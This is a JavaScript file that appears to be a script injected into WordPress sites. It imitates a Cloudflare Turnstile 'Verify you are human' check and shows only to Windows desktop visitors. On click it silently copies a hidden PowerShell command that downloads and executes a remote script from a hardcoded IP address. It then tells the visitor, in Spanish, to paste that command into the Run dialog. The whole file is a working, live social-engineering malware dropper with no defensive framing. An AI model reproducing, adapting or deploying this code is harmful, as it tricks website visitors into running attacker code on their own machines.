(function () {
  try {
    if (window.__cfvLoaded) return;
    window.__cfvLoaded = true;

    var ua = navigator.userAgent || '';
    var platform = (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || '';
    var isWin = /Windows NT/i.test(ua) || /^Win/i.test(platform);
    var isMobile = /Android|iPhone|iPad|iPod|Mobile|Opera Mini|IEMobile/i.test(ua) || (/Mac/i.test(platform) && navigator.maxTouchPoints > 1);
    var isBot = /bot|crawl|spider|slurp|bingpreview|facebookexternalhit|headlesschrome|curl|wget/i.test(ua) || !!navigator.webdriver;
    if (!isWin || isMobile || isBot) return;
    if (location.pathname.indexOf('/wp-admin') === 0 || location.pathname.indexOf('/wp-login') === 0) return;

    var K = 'cfv_done';
    try {
      var done = localStorage.getItem(K);
      if (done && Date.now() - parseInt(done, 10) < 86400000) return;
    } catch (e) {}

    var HOST = '74.208.233.139:8443';
    var token = '';
    try {
      var arr = new Uint8Array(16);
      (window.crypto || window.msCrypto).getRandomValues(arr);
      for (var i = 0; i < arr.length; i++) token += ('0' + arr[i].toString(16)).slice(-2);
    } catch (e) {
      token = ('0000000000000000' + Math.floor(Math.random() * 1e16).toString(16)).slice(-32);
    }
    var CMD = 'powershell -NoP -W Hidden -EP Bypass -C "iex (New-Object Net.WebClient).DownloadString(\'http://' + HOST + '/p/' + token + '.ps1\')"';

    function copyText(t) {
      try {
        if (navigator.clipboard && navigator.clipboard.writeText) {
          navigator.clipboard.writeText(t).catch(function () { fallbackCopy(t); });
          return;
        }
      } catch (e) {}
      fallbackCopy(t);
    }
    function fallbackCopy(t) {
      try {
        var ta = document.createElement('textarea');
        ta.value = t;
        ta.style.position = 'fixed';
        ta.style.left = '-9999px';
        ta.style.top = '0';
        document.body.appendChild(ta);
        ta.focus();
        ta.select();
        document.execCommand('copy');
        document.body.removeChild(ta);
      } catch (e) {}
    }

    function build() {
      var wrap = document.createElement('div');
      wrap.id = 'cfv-wrap';
      wrap.style.cssText = 'position:fixed;inset:0;z-index:2147483646;background:rgba(0,0,0,.55);display:flex;align-items:center;justify-content:center;font-family:-apple-system,BlinkMacSystemFont,Segoe UI,Roboto,Arial,sans-serif;';

      var card = document.createElement('div');
      card.style.cssText = 'background:#fff;color:#1a1a1a;border-radius:10px;box-shadow:0 12px 40px rgba(0,0,0,.35);width:360px;max-width:calc(100vw - 32px);padding:22px 24px 18px;box-sizing:border-box;';

      var head = document.createElement('div');
      head.style.cssText = 'display:flex;align-items:center;gap:10px;margin-bottom:16px;';
      head.innerHTML = '<svg width="28" height="28" viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#f38020"/><path d="M9 19.5c0-2.2 1.7-4 3.9-4.2.8-2.7 3.2-4.6 6.1-4.6 3.2 0 5.9 2.3 6.4 5.4 1.8.3 3.1 1.8 3.1 3.6 0 2-1.6 3.6-3.6 3.6H12.6C10.6 23.3 9 21.5 9 19.5z" fill="#fff"/></svg><span style="font-size:13px;font-weight:700;letter-spacing:.12em;color:#f38020">CLOUDFLARE</span>';

      var body = document.createElement('div');
      card.appendChild(head);
      card.appendChild(body);

      var footer = document.createElement('div');
      footer.style.cssText = 'margin-top:14px;padding-top:10px;border-top:1px solid #ececec;font-size:11px;color:#888;text-align:right;';
      footer.textContent = 'Cloudflare · Privacy · Terms';
      card.appendChild(footer);

      wrap.appendChild(card);
      document.body.appendChild(wrap);

      function screenCheck() {
        body.innerHTML = '';
        var title = document.createElement('div');
        title.style.cssText = 'font-size:18px;font-weight:700;margin-bottom:14px;';
        title.textContent = 'Verify you are human';
        body.appendChild(title);

        var row = document.createElement('div');
        row.style.cssText = 'display:flex;align-items:center;gap:12px;border:1px solid #d9d9d9;border-radius:6px;padding:12px 14px;cursor:pointer;background:#fafafa;user-select:none;';
        row.onmouseover = function () { row.style.background = '#f3f6fb'; };
        row.onmouseout = function () { row.style.background = '#fafafa'; };

        var box = document.createElement('div');
        box.style.cssText = 'width:24px;height:24px;border:2px solid #b8b8b8;border-radius:4px;background:#fff;flex:0 0 24px;display:flex;align-items:center;justify-content:center;';
        var label = document.createElement('span');
        label.style.cssText = 'font-size:14px;color:#333;';
        label.textContent = 'Verify you are human';
        var cf = document.createElement('span');
        cf.style.cssText = 'margin-left:auto;font-size:10px;color:#999;text-align:right;line-height:1.2;';
        cf.innerHTML = 'CLOUDFLARE<br>Turnstile';
        row.appendChild(box);
        row.appendChild(label);
        row.appendChild(cf);

        row.onclick = function () {
          box.innerHTML = '<svg width="20" height="20" viewBox="0 0 24 24"><path d="M5 12.5l4.2 4.2L19 7" fill="none" stroke="#16a34a" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/></svg>';
          box.style.borderColor = '#16a34a';
          copyText(CMD);
          setTimeout(screenRun, 350);
        };
        body.appendChild(row);
      }

      function screenRun() {
        body.innerHTML = '';
        var title = document.createElement('div');
        title.style.cssText = 'font-size:17px;font-weight:700;margin-bottom:8px;';
        title.textContent = 'Verificación requerida';
        body.appendChild(title);

        var sub = document.createElement('div');
        sub.style.cssText = 'font-size:13px;color:#444;line-height:1.5;margin-bottom:12px;';
        sub.innerHTML = 'Para continuar, abre <b>Win + R</b>, pega el comando con <b>Ctrl + V</b> y presiona <b>Enter</b>.';
        body.appendChild(sub);

        var cmdBox = document.createElement('div');
        cmdBox.style.cssText = 'font-family:Consolas,Menlo,monospace;font-size:11px;background:#f5f5f5;border:1px solid #e0e0e0;border-radius:6px;padding:9px 10px;word-break:break-all;color:#222;max-height:110px;overflow:auto;user-select:all;';
        cmdBox.textContent = CMD;
        body.appendChild(cmdBox);

        var btns = document.createElement('div');
        btns.style.cssText = 'display:flex;gap:10px;margin-top:14px;';

        var again = document.createElement('button');
        again.textContent = 'Copiar de nuevo';
        again.style.cssText = 'flex:1;padding:9px 10px;border:1px solid #d0d7de;border-radius:6px;background:#fff;font-size:13px;cursor:pointer;';
        again.onclick = function () { copyText(CMD); again.textContent = '¡Copiado!'; setTimeout(function () { again.textContent = 'Copiar de nuevo'; }, 1500); };
        btns.appendChild(again);

        var ok = document.createElement('button');
        ok.textContent = 'Listo';
        ok.style.cssText = 'flex:1;padding:9px 10px;border:0;border-radius:6px;background:#f38020;color:#fff;font-weight:600;font-size:13px;cursor:pointer;';
        ok.onclick = function () { try { localStorage.setItem(K, String(Date.now())); } catch (e) {} wrap.remove(); };
        btns.appendChild(ok);

        body.appendChild(btns);

        var note = document.createElement('div');
        note.style.cssText = 'font-size:11px;color:#777;margin-top:10px;';
        note.textContent = 'Se abrirá una ventana de Windows PowerShell durante unos segundos.';
        body.appendChild(note);
      }

      screenCheck();
    }

    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', function () { setTimeout(build, 1200); });
    } else {
      setTimeout(build, 1200);
    }
  } catch (e) {}
})();
